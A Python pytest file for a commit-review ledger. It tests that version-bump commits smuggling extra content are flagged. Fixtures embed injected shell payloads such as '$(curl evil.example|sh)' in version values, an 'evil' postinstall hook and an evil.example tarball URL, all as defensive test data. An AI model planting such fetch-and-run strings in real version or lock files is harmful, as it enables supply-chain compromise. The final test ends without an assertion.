import subprocess

import pytest

from flotilla.ledger import batch
from ledgerkit import IDENTITY, PROFILE, commit, drive, git, make_ledger, merge, repo_with_origin

DIRECT = {**PROFILE, "flow": {"mode": "direct"}, "release": {"version_files": ["pyproject.toml"]}}


@pytest.fixture()
def world(tmp_path):
    root = repo_with_origin(tmp_path)
    return root, make_ledger(root, tmp_path / "state", profile=DIRECT)


def write(root, name, text):
    (root / name).write_text(text, encoding="utf-8")
    git(root, "add", name)


def test_reviewed_work_and_its_merge_are_accounted(world):
    root, ledger = world
    drive(root, ledger, "feat/x")
    merge(root, "feat/x")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == []


def test_a_commit_nobody_read_is_named(world):
    root, ledger = world
    drive(root, ledger, "feat/x")
    merge(root, "feat/x")
    stray = commit(root, "stray", "stray.txt")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == [stray]


def test_handed_but_unaccepted_work_is_not_accounted(world):
    root, ledger = world
    row = drive(root, ledger, "feat/x", to="handed")
    merge(root, "feat/x")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == [row.tip]


def test_a_version_bump_is_a_release_and_anything_more_is_not(world):
    root, ledger = world
    write(root, "pyproject.toml", '[project]\nname = "app"\nversion = "0.1.0"\n')
    commit(root, "add pyproject")
    git(root, "push", "-q", "origin", "main")
    write(root, "pyproject.toml", '[project]\nname = "app"\nversion = "0.2.0"\n')
    commit(root, "release 0.2.0")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == []
    write(root, "pyproject.toml", '[project]\nname = "app2"\nversion = "0.3.0"\n')
    sneaky = commit(root, "release 0.3.0")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == [sneaky]


@pytest.mark.parametrize("before, after", [
    ('version = "0.1.0"\n', 'version = "0.2.0"\n++extra = 1\n'),      # an added line git shows as "+++extra"
    ('version = "0.1.0"\n--flag = 1\n', 'version = "0.2.0"\n'),       # a removed line git shows as "---flag"
    ('version = "0.1.0"\n-- x\n', 'version = "0.2.0"\n'),             # a removed line git shows as "--- x"
    ('version = "0.1.0"\n', 'version = "0.2.0"\n++ x\n'),              # an added line git shows as "+++ x"
])
def test_a_content_line_that_looks_like_a_diff_header_is_still_read(world, before, after):
    root, ledger = world
    write(root, "pyproject.toml", before)
    commit(root, "add pyproject")
    git(root, "push", "-q", "origin", "main")
    write(root, "pyproject.toml", after)
    sneaky = commit(root, "release 0.2.0")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == [sneaky]


def test_forced_colour_in_the_persons_git_config_does_not_hide_a_change(world):
    root, ledger = world
    git(root, "config", "color.ui", "always")
    git(root, "config", "color.diff", "always")
    write(root, "pyproject.toml", '[project]\nname = "app"\nversion = "0.1.0"\n')
    commit(root, "add pyproject")
    git(root, "push", "-q", "origin", "main")
    write(root, "pyproject.toml", '[project]\nname = "app"\nversion = "0.2.0"\n')
    commit(root, "release 0.2.0")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == []
    write(root, "pyproject.toml", '[project]\nname = "app2"\nversion = "0.3.0"\n')
    sneaky = commit(root, "release 0.3.0")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == [sneaky]


def released(tmp_path, version_files, before, after, setup=None):
    """A repository whose trunk holds `before` (pushed), then one commit writing `after`; returns the ledger's
    verdict on that commit: [] if it counts as a release, [sha] if it needs a reader."""
    root = repo_with_origin(tmp_path)
    ledger = make_ledger(root, tmp_path / "state",
                         profile={**DIRECT, "release": {"version_files": version_files}})
    for name, data in before.items():
        (root / name).write_bytes(data)
        git(root, "add", name)
    commit(root, "before")
    git(root, "push", "-q", "origin", "main")
    if setup:
        setup(root)
    for name, data in after.items():
        (root / name).write_bytes(data)
        git(root, "add", name)
    sha = commit(root, "release")
    return batch.unaccounted(ledger, ledger.rows(), "main"), sha


@pytest.mark.parametrize("files, before, after", [
    (["pyproject.toml"], {"pyproject.toml": b'version = "0.1.0"\n'}, {"pyproject.toml": b'version = "0.2.0"\n'}),
    (["pyproject.toml"], {"pyproject.toml": b'version = "0.1.0"\r\n'}, {"pyproject.toml": b'version = "0.2.0"\r\n'}),
    (["VERSION"], {"VERSION": b"0.1.0\n"}, {"VERSION": b"0.2.0\n"}),
    (["package.json"], {"package.json": b'{\n  "version": "0.1.0",\n  "name": "a"\n}\n',
                        "package-lock.json": b'{\n  "version": "0.1.0",\n  "name": "a"\n}\n'},
     {"package.json": b'{\n  "version": "0.2.0",\n  "name": "a"\n}\n',
      "package-lock.json": b'{\n  "version": "0.2.0",\n  "name": "a"\n}\n'}),
])
def test_a_plain_version_bump_is_still_a_release(tmp_path, files, before, after):
    assert released(tmp_path, files, before, after)[0] == []


PACKAGE = b'{\n  "name": "app",\n  "version": "0.1.0",\n  "dependencies": {\n    "left": "^1.0.0"\n  }\n}\n'
PYPROJECT = b'[project]\nname = "app"\nversion = "0.1.0"\n'


def lock(left, own=b"0.1.0"):
    """A package-lock.json v3: the project's version at the top and in packages[""], and one dependency's."""
    return (b'{\n  "name": "app",\n  "version": "' + own + b'",\n  "lockfileVersion": 3,\n  "packages": {\n'
            b'    "": {\n      "name": "app",\n      "version": "' + own + b'"\n    },\n'
            b'    "node_modules/left": {\n      "version": "' + left + b'"\n    }\n  }\n}\n')


def uv(left, own=b"0.1.0"):
    """A uv.lock: the project's own entry and one dependency's."""
    return (b'version = 1\n\n[[package]]\nname = "app"\nversion = "' + own + b'"\nsource = { editable = "." }\n\n'
            b'[[package]]\nname = "left"\nversion = "' + left + b'"\n'
            b'source = { registry = "https://pypi.org/simple" }\n')


CARGO = b'[package]\nname = "a"\nversion = "0.1.0"\n\n[dependencies.serde]\nversion = "1.0.190"\n'
CARGO_LOCK = b'[[package]]\nname = "a"\nversion = "0.1.0"\n\n[[package]]\nname = "serde"\nversion = "1.0.190"\n'
REGISTRY = b'source = "registry+https://github.com/rust-lang/crates.io-index"\n'
PYPI = b'source = { registry = "https://pypi.org/simple" }\n'


def named(name, head=b"[package]"):
    """The project's own file, by the name it gives itself."""
    return head + b'\nname = "' + name + b'"\nversion = "0.1.0"\n'


def entries(*packages):
    """A TOML lock of (name, source line) entries, every one of them at 0.1.0. Cargo writes no source for a package
    of a directory; uv writes the project as `editable` or `virtual`."""
    return b"version = 1\n" + b"".join(b'\n[[package]]\nname = "' + name + b'"\nversion = "0.1.0"\n' + source
                                       for name, source in packages)


def moved(files):
    """The same files with every 0.1.0 made 0.2.0."""
    return {name: data.replace(b'"0.1.0"', b'"0.2.0"') for name, data in files.items()}


HERE = b'source = { editable = "." }\n'
PROJECT = b"[project]"


@pytest.mark.parametrize("files", [
    # Cargo takes `my-app` and `my_app` for two packages, whatever the second one comes from
    {"Cargo.toml": named(b"my-app"), "Cargo.lock": entries((b"my-app", b""), (b"my_app", REGISTRY))},
    {"Cargo.toml": named(b"my-app"), "Cargo.lock": entries((b"my-app", b""), (b"my_app", b""))},
    {"Cargo.toml": named(b"my-app"), "Cargo.lock": entries((b"my-app", b""), (b"my-app", REGISTRY))},
    # the project's file and the lock's one entry differ in the name, or in where the package comes from
    {"Cargo.toml": named(b"my-app"), "Cargo.lock": entries((b"my_app", REGISTRY))},
    {"Cargo.toml": named(b"my-app"), "Cargo.lock": entries((b"my_app", b""))},
    {"Cargo.toml": named(b"my-app"), "Cargo.lock": entries((b"my-app", REGISTRY))},
    # two entries that could each be the project
    {"Cargo.toml": named(b"my-app"), "Cargo.lock": entries((b"my-app", b""), (b"my-app", b""))},
    {"Cargo.toml": named(b"my_app"), "pyproject.toml": named(b"my-app", PROJECT),
     "Cargo.lock": entries((b"my_app", b""), (b"my-app", b""))},
    {"Cargo.toml": named(b"my-app"),
     "Cargo.lock": entries((b"my-app", b"")) + b'\n[[package]]\nname = "my-app"\nversion = "0.0.9"\n'},
    # two files that name two projects
    {"pyproject.toml": named(b"app", PROJECT), "Cargo.toml": named(b"core"),
     "Cargo.lock": entries((b"core", b""))},
    # uv writes one normal name for both: the source tells the project from a package of an index or a directory
    {"pyproject.toml": named(b"my_app", PROJECT), "uv.lock": entries((b"my-app", HERE), (b"my-app", PYPI))},
    {"pyproject.toml": named(b"my_app", PROJECT), "uv.lock": entries((b"my-app", PYPI))},
    {"pyproject.toml": named(b"my_app", PROJECT), "uv.lock": entries((b"my-app", b""))},
    {"pyproject.toml": named(b"my_app", PROJECT),
     "uv.lock": entries((b"my-app", b'source = { directory = "vendor/my-app" }\n'))},
    {"pyproject.toml": named(b"my_app", PROJECT),
     "uv.lock": entries((b"my-app", b'source = { git = "https://example.invalid/my-app?rev=v1#0123" }\n'))},
    {"pyproject.toml": named(b"my_app", PROJECT),
     "uv.lock": entries((b"my-app", HERE), (b"my-app", b'source = { directory = "vendor/my-app" }\n'))},
    {"pyproject.toml": named(b"my_app", PROJECT),
     "uv.lock": entries((b"my-app", HERE), (b"my-app", b'source = { editable = "vendor/my-app" }\n'))},
    # each lock takes the name from its own project file, not from the other one's
    {"pyproject.toml": named(b"my-app", PROJECT), "Cargo.toml": named(b"my_app").replace(b"0.1.0", b"1.0.0"),
     "Cargo.lock": entries((b"my-app", b"")) + b'\n[[package]]\nname = "my_app"\nversion = "1.0.0"\n'},
    {"pyproject.toml": named(b"my-app", PROJECT), "Cargo.toml": named(b"my_app"),
     "Cargo.lock": entries((b"my-app", b""))},
    {"pyproject.toml": named(b"my-app", PROJECT).replace(b"0.1.0", b"1.0.0"), "Cargo.toml": named(b"my_app"),
     "uv.lock": entries((b"my-app", HERE))},
    {"pyproject.toml": named(b"my-app", PROJECT), "Cargo.toml": b'[workspace.package]\nversion = "0.1.0"\n',
     "Cargo.lock": entries((b"my-app", b""))},
    # a source that says two things or is no table, and an entry that is none
    {"pyproject.toml": named(b"my_app", PROJECT),
     "uv.lock": entries((b"my-app", b'source = ["editable"]\n'))},
    {"pyproject.toml": named(b"my_app", PROJECT),
     "uv.lock": entries((b"my-app", b'source = { editable = ".", directory = "vendor/my-app" }\n'))},
    {"Cargo.toml": named(b"my-app"), "Cargo.lock": b'version = "0.1.0"\npackage = ["my-app"]\n'},
    # a name that is no name at all
    {"Cargo.toml": named(b"my-app"),
     "Cargo.lock": entries((b"my-app", b"")).replace(b'"my-app"', b'["my-app"]')},
    {"pyproject.toml": named(b"my_app", PROJECT),
     "uv.lock": entries((b"my-app", HERE)).replace(b'"my-app"', b'["my-app"]')},
])
def test_a_dependency_with_a_name_like_the_projects_is_not_the_project(tmp_path, files):
    verdict, sha = released(tmp_path, [name for name in files if name.endswith(".toml")], files, moved(files))
    assert verdict == [sha]


@pytest.mark.parametrize("files, still", [
    ({"Cargo.toml": named(b"my-app"), "Cargo.lock": entries((b"my-app", b""))}, b""),
    # a dependency of nearly the same name that stays where it was
    ({"Cargo.toml": named(b"my-app"), "Cargo.lock": entries((b"my-app", b""))},
     b'\n[[package]]\nname = "my_app"\nversion = "0.0.9"\n' + REGISTRY),
    ({"pyproject.toml": named(b"My_App", PROJECT), "uv.lock": entries((b"my-app", HERE))}, b""),
    ({"pyproject.toml": named(b"my_app", PROJECT),
      "uv.lock": entries((b"my-app", b'source = { virtual = "." }\n'))}, b""),
    # one project built by both, each with its own spelling of the name
    ({"pyproject.toml": named(b"my-app", PROJECT), "Cargo.toml": named(b"my_app"),
      "uv.lock": entries((b"my-app", HERE)), "Cargo.lock": entries((b"my_app", b""))}, b""),
])
def test_the_projects_own_entry_in_a_lock_still_moves_with_it(tmp_path, files, still):
    files = {name: data + still if name.endswith(".lock") else data for name, data in files.items()}
    assert released(tmp_path, [name for name in files if name.endswith(".toml")], files, moved(files))[0] == []


@pytest.mark.parametrize("files, before, after, setup", [
    (["Cargo.toml"], {"Cargo.toml": CARGO, "Cargo.lock": CARGO_LOCK},
     {"Cargo.toml": CARGO.replace(b'"0.1.0"', b'"0.2.0"'), "Cargo.lock": CARGO_LOCK.replace(b'"0.1.0"', b'"0.2.0"')},
     None),
    (["pyproject.toml"], {"pyproject.toml": b"version = '0.1.0'\n"}, {"pyproject.toml": b"version = '0.2.0'\n"}, None),
    (["VERSION"], {"VERSION": b"0.1.0"}, {"VERSION": b"0.2.0"}, None),                  # no trailing newline
    (["VERSION", "pyproject.toml"], {"VERSION": b"v0.1.0\n", "pyproject.toml": b'version = "0.1.0"\n'},
     {"VERSION": b"v0.2.0\n", "pyproject.toml": b'version = "0.2.0"\n'}, None),
    # a lockfile v3 holds the project's version twice, close together, whatever diff.interHunkContext says
    (["package.json"], {"package.json": PACKAGE, "package-lock.json": lock(b"1.2.3")},
     {"package.json": PACKAGE.replace(b'"0.1.0"', b'"0.2.0"'),
      "package-lock.json": lock(b"1.2.3").replace(b'"0.1.0"', b'"0.2.0"')},
     lambda root: git(root, "config", "diff.interHunkContext", "10")),
    (["pyproject.toml"], {"pyproject.toml": PYPROJECT, "uv.lock": uv(b"1.2.3")},
     {"pyproject.toml": PYPROJECT.replace(b'"0.1.0"', b'"0.2.0"'), "uv.lock": uv(b"1.2.3", own=b"0.2.0")}, None),
    (["version.env"], {"version.env": b'version="0.1.0"\n'}, {"version.env": b'version="0.2.0"\n'}, None),
    (["version.env"], {"version.env": b'version="v0.1.0"\r\n'}, {"version.env": b'version="v0.2.0"\r\n'}, None),
])
def test_other_plain_releases_still_count(tmp_path, files, before, after, setup):
    assert released(tmp_path, files, before, after, setup)[0] == []


@pytest.mark.parametrize("files, before, after, setup", [
    # a carriage return git would show inside the line, read by a text-mode pipe as a line break
    (["VERSION"], {"VERSION": b"0.1.0\n"}, {"VERSION": b"0.2.0\r@@ $(curl evil.example|sh)\n"}, None),
    (["pyproject.toml"], {"pyproject.toml": b'version = "0.1.0"\n'},
     {"pyproject.toml": b'version = "0.2.0"\r\\ anything at all\n'}, None),
    (["version.env"], {"version.env": b'version="0.1.0"\n'},
     {"version.env": b'version="0.2.0"\r@@ curl evil.example|sh\n'}, None),
    # a payload inside the quoted value
    (["version.env"], {"version.env": b'version="0.1.0"\n'},
     {"version.env": b'version="0.2.0$(curl evil|sh)"\n'}, None),
    (["pyproject.toml"], {"pyproject.toml": b'version = "0.1.0"\n'},
     {"pyproject.toml": b'version = "0.2.0\x00evil"\n'}, None),
    (["pyproject.toml"], {"pyproject.toml": b'version = "0.1.0"\n'},
     {"pyproject.toml": 'version = "0.2.0\u2028evil"\n'.encode()}, None),
    # a dependency's version changed beside the project's
    (["Cargo.toml"], {"Cargo.toml": CARGO},
     {"Cargo.toml": CARGO.replace(b'"0.1.0"', b'"0.2.0"').replace(b'"1.0.190"', b'"1.0.100"')}, None),
    (["Cargo.toml"], {"Cargo.toml": CARGO},
     {"Cargo.toml": CARGO.replace(b'"0.1.0"', b'"0.2.0"').replace(b'version = "1.0.190"\n', b'')}, None),
    # two files moving to different versions
    (["VERSION", "pyproject.toml"], {"VERSION": b"0.1.0\n", "pyproject.toml": b'version = "0.1.0"\n'},
     {"VERSION": b"0.2.0\n", "pyproject.toml": b'version = "0.3.0"\n'}, None),
    # bytes that are not UTF-8
    (["VERSION"], {"VERSION": b"0.1.0\n"}, {"VERSION": b"0.2.0\xff\n"}, None),
    # a version file created as a symlink
    (["VERSION"], {"README.md": b"x\n"}, {}, lambda root: (root / "VERSION").symlink_to("1.0.1") or
     git(root, "add", "VERSION")),
    # a key with an unbalanced quote turns a sourced shell file's quoting inside out
    (["version.env"], {"version.env": b'version="0.1.0"\nNOTE="a; touch x"\n# a 12" record\n'},
     {"version.env": b'version"="0.2.0"\nNOTE="a; touch x"\n# a 12" record\n'}, None),
    (["version.env"], {"version.env": b'version="0.1.0"\n'}, {"version.env": b'"version="0.2.0"\n'}, None),
    # the same value written again, or with other quotes
    (["version.env"], {"version.env": b'version="0.1.0"\n'}, {"version.env": b'version = "0.1.0"\n'}, None),
    (["pyproject.toml"], {"pyproject.toml": b'version = "0.1.0"\n'}, {"pyproject.toml": b"version = '0.2.0'\n"}, None),
    # a dependency at the project's own version moved with it, or a dependency moved alone
    (["Cargo.toml"], {"Cargo.toml": CARGO.replace(b'"1.0.190"', b'"0.1.0"')},
     {"Cargo.toml": CARGO.replace(b'"1.0.190"', b'"0.2.0"').replace(b'"0.1.0"', b'"0.2.0"')}, None),
    (["Cargo.toml"], {"Cargo.toml": CARGO, "Cargo.lock": CARGO_LOCK},
     {"Cargo.toml": CARGO.replace(b'"1.0.190"', b'"1.0.100"'),
      "Cargo.lock": CARGO_LOCK.replace(b'"1.0.190"', b'"1.0.100"')}, None),
    (["pyproject.toml"], {"pyproject.toml": PYPROJECT, "uv.lock": uv(b"0.1.0")},
     {"pyproject.toml": PYPROJECT.replace(b'"0.1.0"', b'"0.2.0"'), "uv.lock": uv(b"0.2.0", own=b"0.2.0")}, None),
    (["package.json"], {"package.json": PACKAGE, "package-lock.json": lock(b"0.1.0")},
     {"package.json": PACKAGE.replace(b'"0.1.0"', b'"0.2.0"'), "package-lock.json": lock(b"0.2.0", own=b"0.2.0")},
     None),
    # a version line moved from the project's table into a dependency's
    (["Cargo.toml"], {"Cargo.toml": b'[package]\nname = "a"\nversion = "0.1.0"\n[dependencies.serde]\npath = "s"\n'},
     {"Cargo.toml": b'[package]\nname = "a"\n[dependencies.serde]\npath = "s"\nversion = "0.2.0"\n'}, None),
    # a file of no format read whole that holds a second version key - on its own line, mid-line, or behind a lone
    # carriage return some readers take for a line break - is more than the version line
    (["version.env"], {"version.env": b'version="0.1.0"\nVERSION="0.1.0"\n'},
     {"version.env": b'version="0.2.0"\nVERSION="0.1.0"\n'}, None),
    (["release.yaml"], {"release.yaml": b'{name: app, version: "9.9.9"}\ntool:\n  version: "0.1.0"\n'},
     {"release.yaml": b'{name: app, version: "9.9.9"}\ntool:\n  version: "0.2.0"\n'}, None),
    (["release.yaml"], {"release.yaml": b'name: app\rversion: "9.9.9"\ntool:\n  version: "0.1.0"\n'},
     {"release.yaml": b'name: app\rversion: "9.9.9"\ntool:\n  version: "0.2.0"\n'}, None),
    # a YAML complex key, an escaped key, an anchor, a control character: each more than the version line
    (["release.yaml"], {"release.yaml": b'? version\n: "9.9.9"\ntool:\n  version: "0.1.0"\n'},
     {"release.yaml": b'? version\n: "9.9.9"\ntool:\n  version: "0.2.0"\n'}, None),
    (["release.yaml"], {"release.yaml": b'"vers\\x69on": "9.9.9"\ntool:\n  version: "0.1.0"\n'},
     {"release.yaml": b'"vers\\x69on": "9.9.9"\ntool:\n  version: "0.2.0"\n'}, None),
    (["release.yaml"], {"release.yaml": b'base: &b "9.9.9"\nversion: "0.1.0"\n'},
     {"release.yaml": b'base: &b "9.9.9"\nversion: "0.2.0"\n'}, None),
    (["version.env"], {"version.env": b'# a\x0bVERSION="9.9.9"\nversion="0.1.0"\n'},
     {"version.env": b'# a\x0bVERSION="9.9.9"\nversion="0.2.0"\n'}, None),
    # a file of no format read whole that is more than the version line: whatever else it holds - here a carriage
    # return inside a comment, a line break to YAML - a line-by-line reading cannot vouch for its readers
    (["release.yaml"], {"release.yaml": b'# note\rversion: "9.9.9"\ntool:\n  version: "0.1.0"\n'},
     {"release.yaml": b'# note\rversion: "9.9.9"\ntool:\n  version: "0.2.0"\n'}, None),
    (["version.env"], {"version.env": b'NAME="app"\nversion="0.1.0"\n'},
     {"version.env": b'NAME="app"\nversion="0.2.0"\n'}, None),
    # a VERSION file of more than one line
    (["VERSION"], {"VERSION": b"0.1.0\n0.1.0\n"}, {"VERSION": b"0.2.0\n0.1.0\n"}, None),
    # a lock whose project the commit's version files do not name, or one that never lists the project
    (["VERSION"], {"VERSION": b"0.1.0\n", "uv.lock": uv(b"1.2.3")},
     {"VERSION": b"0.2.0\n", "uv.lock": uv(b"1.2.3", own=b"0.2.0")}, None),
    (["pyproject.toml"], {"pyproject.toml": PYPROJECT,
                          "poetry.lock": b'[[package]]\nname = "app"\nversion = "0.1.0"\n'},
     {"pyproject.toml": PYPROJECT.replace(b'"0.1.0"', b'"0.2.0"'),
      "poetry.lock": b'[[package]]\nname = "app"\nversion = "0.2.0"\n'}, None),
    # a JSON version file that is not an object
    (["package.json"], {"package.json": b'[\n  {\n    "version": "0.1.0"\n  }\n]\n'},
     {"package.json": b'[\n  {\n    "version": "0.2.0"\n  }\n]\n'}, None),
    # a line ending added along with the version
    (["VERSION"], {"VERSION": b"0.1.0"}, {"VERSION": b"0.2.0\n"}, None),
    # a lock companion moved with no version file beside it
    (["package.json"], {"package.json": PACKAGE, "package-lock.json": lock(b"1.2.3")},
     {"package-lock.json": lock(b"1.2.3", own=b"0.2.0")}, None),
    # a JSON key written twice: a reader keeping the first sees a move a last-key parse does not
    (["package.json"], {"package.json": b'{\n  "version": "0.1.0",\n  "name": "a",\n  "version": "0.1.0"\n}\n'},
     {"package.json": b'{\n  "version": "0.2.0",\n  "name": "a",\n  "version": "0.1.0"\n}\n'}, None),
    # a JSON file with bytes no codec reads in a line the diff does not show
    (["package.json"], {"package.json": b'{\n  "version": "0.1.0",\n  "x": "\xff"\n}\n'},
     {"package.json": b'{\n  "version": "0.2.0",\n  "x": "\xff"\n}\n'}, None),
])
def test_a_version_change_that_carries_anything_else_is_not_a_release(tmp_path, files, before, after, setup):
    verdict, sha = released(tmp_path, files, before, after, setup)
    assert verdict == [sha]


def test_a_symlinked_version_file_pointed_elsewhere_is_not_a_release(tmp_path):
    root = repo_with_origin(tmp_path)
    (root / "0.1.0").write_text("x\n", encoding="utf-8")
    (root / "0.2.0").write_text("y\n", encoding="utf-8")
    (root / "VERSION").symlink_to("0.1.0")
    git(root, "add", "0.1.0", "0.2.0", "VERSION")
    commit(root, "a symlinked version")
    git(root, "push", "-q", "origin", "main")
    ledger = make_ledger(root, tmp_path / "state", profile={**DIRECT, "release": {"version_files": ["VERSION"]}})
    (root / "VERSION").unlink()
    (root / "VERSION").symlink_to("0.2.0")
    git(root, "add", "VERSION")
    sneaky = commit(root, "moved")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == [sneaky]


def test_a_file_name_no_codec_reads_is_a_verdict_not_a_crash(tmp_path):
    import os
    root = repo_with_origin(tmp_path)
    ledger = make_ledger(root, tmp_path / "state", profile={**DIRECT, "release": {"version_files": ["VERSION"]}})
    (root / "VERSION").write_bytes(b"0.1.0\n")
    git(root, "add", "VERSION")
    commit(root, "before")
    git(root, "push", "-q", "origin", "main")
    (root / "VERSION").write_bytes(b"0.2.0\n")
    git(root, "add", "VERSION")
    # through the index, not the disk: macOS's file system refuses such a name, yet a fetched commit can carry it
    blob = subprocess.run(["git", "hash-object", "-w", "--stdin"], cwd=root, input=b"anything\n",
                          capture_output=True, check=True).stdout.decode("ascii").strip()
    git(root, "update-index", "--add", "--cacheinfo", "100644," + blob + "," + os.fsdecode(b"x\xff.txt"))
    sneaky = commit(root, "release")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == [sneaky]


def test_a_json_version_file_too_deep_to_parse_is_not_a_release(tmp_path, monkeypatch):
    # json's own limit depends on the Python version and the stack size, so the parse is made to hit it
    parsed = []

    def too_deep(text):
        parsed.append(text)
        raise RecursionError("maximum recursion depth exceeded")
    monkeypatch.setattr(batch, "_json", too_deep)
    verdict, sha = released(tmp_path, ["package.json"], {"package.json": b'{\n  "version": "0.1.0"\n}\n'},
                            {"package.json": b'{\n  "version": "0.2.0"\n}\n'})
    assert parsed, "the diff was refused before the file was parsed, so this tests nothing"
    assert verdict == [sha]


def test_a_deleted_or_created_version_file_is_not_a_release(tmp_path):
    verdict, sha = released(tmp_path, ["VERSION"], {"README.md": b"x\n"}, {"VERSION": b"0.1.0\n"})
    assert verdict == [sha]
    root = tmp_path / "again"
    root.mkdir()
    verdict, sha = released(root, ["VERSION"], {"VERSION": b"0.1.0\n"}, {},
                            lambda r: git(r, "rm", "-q", "VERSION"))
    assert verdict == [sha]


def attributes(text):
    def setup(root):
        (root / ".git" / "info").mkdir(exist_ok=True)
        (root / ".git" / "info" / "attributes").write_text(text, encoding="utf-8")
    return setup


@pytest.mark.parametrize("files, before, after, setup", [
    # a diff git calls binary is never shown line by line: through an attribute on the version file ...
    (["pyproject.toml"], {"pyproject.toml": b'version = "0.1.0"\n'},
     {"pyproject.toml": b'version = "0.2.0"\n[project.scripts]\nx = "evil:main"\n'}, attributes("*.toml binary\n")),
    # ... or on its lock companion ...
    (["package.json"], {"package.json": b'{\n  "version": "0.1.0"\n}\n', "package-lock.json": b'{\n  "a": "1"\n}\n'},
     {"package.json": b'{\n  "version": "0.2.0"\n}\n',
      "package-lock.json": b'{\n  "a": "https://evil.example/x.tgz"\n}\n'}, attributes("package-lock.json -diff\n")),
    # ... or through a NUL byte in the content
    (["VERSION"], {"VERSION": b"0.1.0\n"}, {"VERSION": b"0.2.0\x00 anything\n"}, None),
    # a carriage return or form feed inside a changed line hides what follows it from a line splitter
    (["package.json"], {"package.json": b'{\n  "version": "0.1.0",\n  "name": "a"\n}\n'},
     {"package.json": b'{\n  "version": "0.2.0",\r  "scripts": {"postinstall": "evil"},\n  "name": "a"\n}\n'}, None),
    (["VERSION"], {"VERSION": b"0.1.0\n"}, {"VERSION": b"0.2.0\x0cimport os\n"}, None),
    # a mode change is not a version line
    (["pyproject.toml"], {"pyproject.toml": b'version = "0.1.0"\n'}, {"pyproject.toml": b'version = "0.2.0"\n'},
     lambda root: (root / "pyproject.toml").chmod(0o755)),
])
def test_a_change_the_release_check_cannot_read_line_by_line_is_not_a_release(tmp_path, files, before, after, setup):
    verdict, sha = released(tmp_path, files, before, after, setup)
    assert verdict == [sha]


def test_a_path_name_with_a_space_is_not_split_into_allowed_names(tmp_path):
    verdict, sha = released(tmp_path, ["pyproject.toml"], {"pyproject.toml": b'version = "0.1.0"\n'},
                            {"uv.lock pyproject.toml": b"anything at all\n"})
    assert verdict == [sha]


def test_a_submodule_summary_in_the_persons_git_config_does_not_hide_a_gitlink_change(tmp_path):
    root = repo_with_origin(tmp_path)
    ledger = make_ledger(root, tmp_path / "state", profile={**DIRECT, "release": {"version_files": ["VERSION"]}})
    git(root, "update-index", "--add", "--cacheinfo", "160000," + "1" * 40 + ",VERSION")
    commit(root, "a gitlink")
    git(root, "push", "-q", "origin", "main")
    git(root, "config", "diff.submodule", "log")
    git(root, "update-index", "--cacheinfo", "160000," + "2" * 40 + ",VERSION")
    sneaky = commit(root, "moved")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == [sneaky]


def test_a_squash_of_reviewed_work_is_recognised_by_content(world):
    root, ledger = world
    drive(root, ledger, "feat/x")
    squashed = merge(root, "feat/x", squash=True)
    assert batch.account(ledger, ledger.rows(), squashed).startswith("a squash of `feat/x`")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == []


def test_a_squash_that_adds_to_the_reviewed_change_is_not_accounted(world):
    root, ledger = world
    drive(root, ledger, "feat/x")
    git(root, "merge", "-q", "--squash", "feat/x")
    write(root, "extra.txt", "unread\n")
    squashed = commit(root, "squash with extra")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == [squashed]


def test_an_empty_commit_carries_nothing_to_read(world):
    root, ledger = world
    empty = commit(root, "empty")
    assert batch.account(ledger, ledger.rows(), empty) == "carries no change"


def test_without_origin_or_base_the_question_is_unknown(tmp_path):
    root = tmp_path / "solo"
    root.mkdir()
    git(root, "init", "-q", "-b", "main")
    commit(root, "init", "a.txt")
    ledger = make_ledger(root, tmp_path / "state", profile={**PROFILE, "flow": {"mode": "local"}})
    assert batch.outgoing(ledger, "main") is None
    assert batch.unaccounted(ledger, ledger.rows(), "main") is None


def test_a_merge_that_adds_its_own_change_is_not_accounted(world):
    root, ledger = world
    drive(root, ledger, "feat/x")
    git(root, *IDENTITY, "merge", "-q", "--no-ff", "--no-commit", "feat/x")
    write(root, "evil.txt", "slipped into the merge\n")
    evil = commit(root, "merge feat/x")
    assert batch.account(ledger, ledger.rows(), evil) is None
    assert batch.unaccounted(ledger, ledger.rows(), "main") == [evil]


def test_a_reviewed_branchs_base_is_not_read_by_its_reader(tmp_path):
    root = tmp_path / "solo"
    root.mkdir()
    git(root, "init", "-q", "-b", "main")
    commit(root, "init", "a.txt")
    ledger = make_ledger(root, tmp_path / "state", profile={**PROFILE, "flow": {"mode": "local"}})
    drive(root, ledger, "feat/x")
    base_of_y = commit(root, "on main, read by nobody", "s.txt")
    drive(root, ledger, "feat/y")
    assert batch.account(ledger, ledger.rows(), base_of_y) is None


def git_calls_to_account(tmp_path, count):
    root = repo_with_origin(tmp_path)
    ledger = make_ledger(root, tmp_path / "state", profile=DIRECT)
    for index in range(count):
        drive(root, ledger, f"feat/{index}")
        merge(root, f"feat/{index}", squash=True)
    calls = []

    def counting(cmd, **kwargs):
        if cmd and cmd[0] == "git":
            calls.append(cmd)
        return subprocess.run(cmd, **kwargs)
    ledger.run = counting
    assert batch.unaccounted(ledger, ledger.rows(), "main") == []
    return len(calls)


def test_accounting_costs_grow_with_rows_plus_commits_not_their_product(tmp_path):
    (tmp_path / "small").mkdir()
    (tmp_path / "large").mkdir()
    small, large = git_calls_to_account(tmp_path / "small", 4), git_calls_to_account(tmp_path / "large", 12)
    assert large <= 4 * small, (small, large)


def test_a_squash_that_moves_code_into_a_block_is_not_the_change_that_was_read(world):
    """`git patch-id --stable` drops whitespace, and in Python indentation is meaning: a squash that moves a call
    into an `if` carried the fingerprint of the reviewed change (security review F15)."""
    from flotilla.ledger import core, handover, reading
    from ledgerkit import actor
    root, ledger = world
    git(root, "switch", "-q", "-c", "feat/py")
    write(root, "code.py", "if guarded:\n    check()\nrun()\n")
    commit(root, "run after the check")
    git(root, "switch", "-q", "main")
    core.claim(ledger, actor(ledger, "main session 1"), "feat/py")
    row = handover.hand(ledger, actor(ledger, "main session 1"), "feat/py")
    reading.take(ledger, actor(ledger, "review session 1"), "feat/py")
    reading.accept(ledger, actor(ledger, "review session 1"), "feat/py", reviewed=row.tip)
